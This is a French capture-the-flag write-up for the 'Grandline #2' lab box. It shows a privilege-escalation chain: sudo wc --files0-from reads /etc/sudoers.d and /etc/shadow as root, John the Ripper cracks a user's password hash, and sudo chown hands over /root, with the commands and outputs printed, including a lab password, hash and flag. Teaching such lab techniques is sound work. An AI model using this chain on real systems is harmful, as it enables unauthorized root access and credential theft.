# Grandline #2

## Techniques used

L'objectif de ce challenge était de récupérer le flag `root.txt`. Cette box est la suite directe de **Grandline**. On reprend donc à partir du compte `zoro`, déjà compromis lors du challenge précédent.

Je me suis d'abord connecté en SSH sur le compte de `zoro` avec les identifiants récupérés précédemment :
```bash
ssh zoro@10.10.0.8
# password: I_G07_L0S7_0Nc3_4G41n
```

Une fois connecté, j'ai commencé l'énumération classique. La commande `sudo -l` a immédiatement révélé une configuration intéressante :
```text
User zoro may run the following commands on grandline:
    (root) NOPASSWD: /usr/bin/wc
```

`wc` est un binaire listé sur **GTFOBins** : il peut être détourné pour lire n'importe quel fichier en root grâce à l'option `--files0-from`. Cette option permet de passer une liste de fichiers à lire ; si le fichier cible contient du texte (comme un flag), `wc` affichera son contenu dans un message d'erreur.

J'ai donc utilisé `wc --files0-from` pour lire des fichiers sensibles en root :
```bash
sudo wc --files0-from=/etc/sudoers.d/zoro 2>&1
sudo wc --files0-from=/etc/sudoers.d/luffy 2>&1
```
Ce qui a révélé les droits sudo de `luffy` :
```text
luffy ALL=(root) NOPASSWD: /bin/chown
```

`luffy` peut donc exécuter `chown` en root, ce qui permet de **changer le propriétaire** de n'importe quel fichier. Pour devenir `luffy`, il me fallait son mot de passe. J'ai lu le hash de `luffy` dans `/etc/shadow` :
```bash
sudo wc --files0-from=/etc/shadow 2>&1
```
```text
luffy:$y$j9T$/eQAkWW1lsj0UU4Nz/Wu30$Gj0pvuvZoAEGXQ/fD/aXgJ9w7JLsipiHJxnq6BkVNLC:20696:0:99999:7:::
```

J'ai copié ce hash sur ma machine Kali et je l'ai cracké avec **John the Ripper** :
```bash
echo '$y$j9T$/eQAkWW1lsj0UU4Nz/Wu30$Gj0pvuvZoAEGXQ/fD/aXgJ9w7JLsipiHJxnq6BkVNLC' > luffy_hash.txt
john luffy_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=crypt
```
Le mot de passe trouvé était `onepiece`.

Je me suis connecté sur le compte de `luffy` avec `su - luffy` (le SSH était bloqué pour cet utilisateur, mais `su` fonctionnait). Une fois en `luffy`, j'ai utilisé `chown` pour changer le propriétaire du dossier `/root` :
```bash
su - luffy
# password: onepiece

sudo chown luffy:luffy /root
ls -la /root/
```

Le listing de `/root/` a révélé un fichier au nom troll : `ThisIsATre4sureDidYouExpectRootDotTXT.txt`. J'ai enfin pu lire le flag :
```text
EPI{R_W3_Phri3nD2_0R_ph032_7h@_KInd_0F_7Hin9_J00_D3CiD3_J00R53lv32}
```

-----

## Tools used

J'ai utilisé ssh pour me connecter sur le compte `zoro`, les commandes d'énumération système (`id`, `sudo -l`) pour identifier les vecteurs d'élévation de privilèges, la technique GTFOBins de `wc --files0-from` pour lire des fichiers sensibles en root, John the Ripper pour cracker le hash de `luffy`, `su` pour changer d'utilisateur, et enfin `chown` pour accéder au dossier `/root/`.

-----

## Commands typed and their output

### Commande 1 : Connexion SSH sur le compte de zoro
```bash
ssh zoro@10.10.0.8
```
Cette commande permet de se connecter en SSH avec le compte `zoro`, déjà compromis lors du challenge précédent.
```text
zoro@grandline:~$
```

### Commande 2 : Vérification des droits sudo
```bash
sudo -l
```
Cette commande liste les commandes que l'utilisateur peut exécuter avec sudo. Elle révèle ici la faille principale.
```text
User zoro may run the following commands on grandline:
    (root) NOPASSWD: /usr/bin/wc
```

### Commande 3 : Lecture des droits sudo de luffy via wc
```bash
sudo wc --files0-from=/etc/sudoers.d/luffy 2>&1
```
Cette commande exploite `wc --files0-from` pour lire le fichier sudoers de `luffy` et découvrir ses droits.
```text
wc: 'luffy ALL=(root) NOPASSWD: /bin/chown'$'\n': No such file or directory
```

### Commande 4 : Lecture du hash de luffy dans /etc/shadow
```bash
sudo wc --files0-from=/etc/shadow 2>&1
```
Cette commande permet de lire le fichier `/etc/shadow` en root et d'extraire le hash de `luffy`.
```text
luffy:$y$j9T$/eQAkWW1lsj0UU4Nz/Wu30$Gj0pvuvZoAEGXQ/fD/aXgJ9w7JLsipiHJxnq6BkVNLC:20696:0:99999:7:::
```

### Commande 5 : Crack du hash de luffy avec John
```bash
echo '$y$j9T$/eQAkWW1lsj0UU4Nz/Wu30$Gj0pvuvZoAEGXQ/fD/aXgJ9w7JLsipiHJxnq6BkVNLC' > luffy_hash.txt
john luffy_hash.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=crypt
```
Cette commande permet de cracker le hash de `luffy` avec le dictionnaire rockyou.
```text
onepiece         (?)
1g 0:00:00:41 DONE
```

### Commande 6 : Changement d'utilisateur vers luffy
```bash
su - luffy
```
Cette commande permet de devenir `luffy` avec le mot de passe trouvé. Le SSH était bloqué pour cet utilisateur, mais `su` fonctionne.
```text
luffy@grandline:/home/zoro$
```

### Commande 7 : Exploitation de chown pour accéder à /root
```bash
sudo chown luffy:luffy /root
ls -la /root/
```
Cette commande change le propriétaire du dossier `/root` pour permettre à `luffy` d'y accéder, puis liste son contenu.
```text
total 32
drwx------ 1 luffy luffy 4096 Aug 31 07:16 .
drwxr-xr-x 1 root  root  4096 Sep 22 13:36 ..
-rw-r--r-- 1 root  root   607 Jul  4 09:05 .bashrc
drwxr-xr-x 3 root  root  4096 Aug 30 22:14 .cache
-rw-r--r-- 1 root  root   132 Jul  4 09:05 .profile
drwx------ 2 root  root  4096 Aug 30 22:13 .ssh
-rw-r--r-- 1 root  root    68 Jul 23 13:42 ThisIsATre4sureDidYouExpectRootDotTXT.txt
drwxr-xr-x 2 root  root  4096 Jul 23 13:42 scripts
```

### Commande 8 : Lecture du flag
```bash
cat /root/ThisIsATre4sureDidYouExpectRootDotTXT.txt
```
Cette commande permet de lire le fichier contenant le flag root.
```text
EPI{R_W3_Phri3nD2_0R_ph032_7h@_KInd_0F_7Hin9_J00_D3CiD3_J00R53lv32}
```